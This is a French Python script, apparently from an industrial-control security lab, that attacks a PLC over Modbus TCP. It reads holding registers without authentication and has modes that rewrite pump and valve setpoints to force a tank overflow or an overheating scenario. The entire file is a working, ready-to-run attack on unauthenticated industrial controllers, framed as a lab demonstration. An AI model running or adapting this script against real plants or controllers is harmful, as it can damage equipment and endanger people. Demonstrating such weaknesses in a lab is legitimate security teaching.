#!/usr/bin/env python3
"""
============================================================
 SkyGuard OT — Script d'attaque de démonstration
------------------------------------------------------------
 À LANCER DEPUIS KALI, contre le PLC du lab UNIQUEMENT.
 Illustre qu'aucune authentification n'est nécessaire pour
 lire puis RÉÉCRIRE les consignes d'un automate en Modbus.

 Prérequis Kali :  pip install pymodbus==3.6.9
 Exemples :
   python3 attack.py --host 192.168.1.174 --read
   python3 attack.py --host 192.168.1.174 --overflow
   python3 attack.py --host 192.168.1.174 --overheat
============================================================
"""
import argparse
import sys
import time

from pymodbus.client import ModbusTcpClient

FC = 3  # holding registers
REG = {0: "consigne pompe", 1: "consigne vanne", 2: "niveau",
       3: "etat", 4: "temperature"}


def connect(host, port):
    c = ModbusTcpClient(host, port=port, timeout=3)
    if not c.connect():
        print(f"[!] Connexion impossible sur {host}:{port}")
        sys.exit(1)
    return c


def dump(c):
    rr = c.read_holding_registers(0, count=5)
    if rr.isError():
        print("[!] Lecture en erreur :", rr)
        return
    print("[*] Registres lus (aucune authentification demandée) :")
    for a, v in enumerate(rr.registers):
        print(f"      HR{a}  {REG[a]:<16} = {v}")


def write(c, addr, val):
    print(f"[+] Écriture HR{addr} ({REG[addr]}) <- {val}")
    c.write_register(addr, val)


def main():
    p = argparse.ArgumentParser(description="Attaque Modbus de démonstration (lab)")
    p.add_argument("--host", required=True, help="IP du PLC (hôte du lab)")
    p.add_argument("--port", type=int, default=502)
    g = p.add_mutually_exclusive_group(required=True)
    g.add_argument("--read", action="store_true", help="Lire tous les registres")
    g.add_argument("--overflow", action="store_true",
                   help="Forcer le débordement (pompe 100 %, vanne 0 %)")
    g.add_argument("--overheat", action="store_true",
                   help="Forcer la surchauffe (pompe 0 %, vanne 100 %)")
    args = p.parse_args()

    c = connect(args.host, args.port)
    try:
        if args.read:
            dump(c)
        elif args.overflow:
            print("[*] Scénario : DÉBORDEMENT de la cuve tampon")
            write(c, 0, 100)   # pompe à fond
            write(c, 1, 0)     # vanne fermée
            print("[*] Observe l'IHM : le niveau va monter jusqu'au débordement.")
        elif args.overheat:
            print("[*] Scénario : SURCHAUFFE du circuit (perte de refroidissement)")
            write(c, 0, 0)     # pompe arrêtée
            write(c, 1, 100)   # vanne ouverte -> vidange
            print("[*] Observe l'IHM : la cuve se vide, la température grimpe.")
        time.sleep(0.3)
        dump(c)
    finally:
        c.close()


if __name__ == "__main__":
    main()
